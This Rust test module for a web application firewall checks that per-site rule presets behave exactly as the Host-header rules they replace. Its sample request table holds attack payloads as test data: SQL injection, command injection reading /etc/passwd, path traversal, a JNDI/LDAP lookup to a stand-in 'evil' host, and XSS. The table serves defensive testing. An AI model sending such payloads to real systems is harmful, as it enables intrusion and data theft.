            paranoia = 2
            allowed_methods = ["GET"]

            [sites."twin.example.com"]
            paranoia = 2
            allowed_methods = ["GET"]

            [sites."pl3.example.com"]
            paranoia = 3
            anomaly_threshold = 10
            allowed_methods = ["GET", "POST", "PUT", "DELETE", "PATCH"]
            exclusions = [{ rules = ["942100"], target = "ARGS:q" }]

            [sites."pl4.example.com"]
            paranoia = 4
            anomaly_threshold = 3
            allowed_content_types = ["application/json", "text/plain"]

            [sites."rpc.example.com"]
            anomaly_threshold = 20
            disable_rules = ["920420"]
            "#,
        )
        .unwrap();
        (config, tuning)
    }

    /// Everything a request leaves behind in the engine that a caller can
    /// read: the intervention, the rules that matched, the messages, the
    /// matched data and TX, without the generated rules' own records (their
    /// ids differ between the two forms, and a Host rule matches where a
    /// preset's rule needs no condition).
    fn trace(
        waf: &Waf,
        host: Option<&str>,
        method: &str,
        uri: &str,
        content_type: Option<&str>,
        body: &[u8],
    ) -> String {
        let mut headers = HeaderMap::new();
        if let Some(host) = host {
            headers.insert("host", host.parse().unwrap());
        }
        headers.insert("accept", "*/*".parse().unwrap());
        headers.insert("user-agent", "Mozilla/5.0".parse().unwrap());
        if let Some(ct) = content_type {
            headers.insert("content-type", ct.parse().unwrap());
            headers.insert("content-length", body.len().into());
        }
        let head = RequestHead {
            method,
            uri,
            version: "HTTP/1.1",
            headers: &headers,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
            scope: None,
        };
        let mut tx = waf.transaction(&head).unwrap();
        if tx.intervention().is_none() {
            tx.append_request_body(body).unwrap();
            let _ = tx.process_request_body();
        }
        let generated = |id: &Option<String>| {
            id.as_deref()
                .and_then(|id| id.parse::<u32>().ok())
                .is_some_and(|id| (FIRST_ID..FIRST_ID + 10_000).contains(&id))
        };
        let mut out = String::new();
        if let Some(i) = tx.intervention() {
            let _ = writeln!(
                out,
                "intervention {} {:?} {:?}",
                i.status, i.rule_ids, i.log
            );
        }
        let rules: Vec<_> = tx
            .matched_rules()
            .iter()
            .filter(|id| !generated(&Some(id.to_string())))
            .collect();
        let _ = writeln!(out, "rules {rules:?}");
        for m in tx.messages().iter().filter(|m| !generated(&m.rule_id)) {
            let _ = writeln!(
                out,
                "message {:?} {:?} {:?} {:?} {:?}",
                m.rule_id, m.msg, m.data, m.severity, m.tags
            );
        }
        for d in tx.matched_data().iter().filter(|d| !generated(&d.rule_id)) {
            let _ = writeln!(out, "data {:?} {:?} {:?}", d.rule_id, d.variable, d.value);
        }
        let mut variables: Vec<_> = tx.tx().iter().collect();
        variables.sort();
        let _ = writeln!(out, "tx {variables:?}");
        out
    }

    /// Requests of every kind GoTestWAF sends, and ordinary ones.
    const SAMPLES: &[(&str, &str, Option<&str>, &[u8])] = &[
        ("GET", "/", None, b""),
        ("GET", "/products?category=books&page=2", None, b""),
        (
            "GET",
            "/?q=1%27%20UNION%20SELECT%20password%20FROM%20users--",
            None,
            b"",
        ),
        ("GET", "/?id=1--", None, b""),
        ("GET", "/console?cmd=%3Bcat%20%2Fetc%2Fpasswd", None, b""),
        ("GET", "/admin?cmd=%3Bcat%20%2Fetc%2Fpasswd", None, b""),
        ("GET", "/static/..%2f..%2fetc%2fpasswd", None, b""),
        (
            "GET",
            "/?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil%2Fa%7D",
            None,
            b"",
        ),
        ("GET", "/?name=%7B%7B7*7%7D%7D", None, b""),
        ("GET", "/?user=*)(uid%3D*", None, b""),
        ("GET", "/?a=%00b", None, b""),
        ("HEAD", "/", None, b""),
        ("OPTIONS", "/", None, b""),
        (
            "PUT",
            "/item/1",
            Some("application/json"),
            br#"{"name":"x"}"#,
        ),
        ("DELETE", "/item/1", None, b""),
        (
            "PATCH",
            "/item/1",
            Some("application/json"),
            br#"{"q":"' OR 1=1--"}"#,
        ),
        ("TRACE", "/", None, b""),
        (
            "POST",
            "/search",
            Some("application/x-www-form-urlencoded"),
            b"q=hello",
        ),
        (
            "POST",
            "/search",
            Some("application/x-www-form-urlencoded"),
            b"q=1' UNION SELECT password FROM users--",
        ),
        (
            "POST",
            "/editor",
            Some("application/x-www-form-urlencoded"),
            b"html=<script>alert(1)</script>",
        ),
        (
            "POST",
            "/editor/save",
            Some("application/x-www-form-urlencoded"),
            b"html=<script>alert(1)</script>",
        ),
        (
            "POST",
            "/editor/../admin",
            Some("application/x-www-form-urlencoded"),
            b"html=<script>alert(1)</script>",
        ),
        (
            "POST",
            "/editor;v=1/admin",
            Some("application/x-www-form-urlencoded"),
            b"html=<script>alert(1)</script>",
        ),
        (
            "POST",
            "/api",
            Some("application/json"),
            br#"{"user":{"$ne":1},"q":"<img src=x onerror=alert(1)>"}"#,
        ),
        (
            "POST",
            "/api",
            Some("text/xml"),
            b"<a><b>&lt;script&gt;alert(1)&lt;/script&gt;</b></a>",
        ),
        (
            "POST",
            "/rpc.Service/Call",
            Some("application/grpc"),
            b"\x00\x00\x00\x00\x05hello",
        ),
        ("POST", "/notes", Some("text/plain"), b"select * from users"),
    ];

    /// The presets do what the rules matching the Host header did, which
    /// they replace: for every host, and for requests whose host no site
    /// names or that have none, the same intervention, matched rules,
    /// messages, matched data and TX, with user rules before the tuning and
    /// after it. And each preset keeps CRS's initialization prepared, as a
    /// rule matching the Host header before it did not.
    #[test]
    fn presets_do_what_host_rules_did() {
        let (config, tuning) = varied();
        let presets = units(&config, &tuning).unwrap().render();
        let host_rules = units(&config, &tuning).unwrap().render_host_rules();
        // Two sites tuned alike share a preset.
        let lines: Vec<_> = presets
            .lines()
            .filter(|l| l.starts_with(PRESET_MAP))
            .collect();
        let preset_of = |host: &str| {
            lines
                .iter()
                .find(|l| l.ends_with(&format!(" host {host}")))
                .map(|l| l.split_whitespace().nth(2).unwrap().to_string())
        };
        assert_eq!(
            preset_of("strict.example.com"),
            preset_of("twin.example.com")
        );
        assert_ne!(
            preset_of("strict.example.com"),
            preset_of("pl3.example.com")
        );
        // The LLM site runs its own settings (methods, content types, input
        // exclusions), which no proxy site shares.
        assert_ne!(preset_of("llm.example.com").as_deref(), Some(NO_PRESET));
        assert_ne!(
            preset_of("llm.example.com"),
            preset_of("strict.example.com")
        );
        // Hosts no site names belong to the catch-all proxy site: they run
        // its defaults (the widened methods, content types and charsets).
        assert!(lines.iter().any(|l| l.ends_with(" other")));

        let mut hosts: Vec<Option<&str>> = config
            .sites
            .iter()
            .flat_map(|s| s.hosts.iter().map(|h| Some(h.as_str())))
            .collect();
        hosts.extend([
            Some("unknown.example"),
            Some("STRICT.Example.com:8443"),
            Some("pl4.example.com:"),
            Some("app.example.com."),
            Some(""),
            None,
        ]);
        // User rules ahead of the tuning (one reads the request and writes
        // TX, which ends the prepared rules) and behind it.
        let user = "SecRule ARGS:debug \"@streq 1\" \"id:1001,phase:1,pass,nolog,setvar:tx.debug=1\"\n\
                    SecRule REQUEST_URI \"@beginsWith /admin\" \"id:1002,phase:1,pass,log,msg:'admin area'\"\n";
        for (before, after) in [("", ""), (user, ""), ("", user)] {
            let old = waf_with(&format!("{before}{host_rules}{after}"));
            let new = waf_with(&format!("{before}{presets}{after}"));
            for host in &hosts {
                for (method, uri, ct, body) in SAMPLES {
                    assert_eq!(
                        trace(&new, *host, method, uri, *ct, body),
                        trace(&old, *host, method, uri, *ct, body),
                        "{host:?} {method} {uri} (user rules before: {}, after: {})",
                        !before.is_empty(),
                        !after.is_empty(),
                    );
                }
            }
        }

        // Every preset's transactions take over all of CRS's initialization,
        // and its own settings with it.
        let base = waf_with("").engine().prepared_rule_count();
        assert!(base > 20, "{base}");
        let old = waf_with(&host_rules);
        let new = waf_with(&presets);
        assert!(old.engine().prepared_rule_count() < base);
        let actions = |tag: &str| {
            presets
                .lines()
                .filter(|l| l.starts_with("SecAction ") && l.contains(tag))
                .count()
        };
        let global = presets
            .lines()
            .filter(|l| l.starts_with("SecAction ") && !l.contains("wafi-preset/"))
            .count();
        assert_eq!(new.engine().prepared_rule_count(), base + global);
        for name in new.engine().ruleset().presets() {
            let preset = new.engine().preset(name);
            assert_eq!(
                new.engine().prepared_rule_count_for(preset),
                base + global + actions(&format!("'wafi-preset/{name}'")),
                "preset {name}"
            );
        }
    }
}
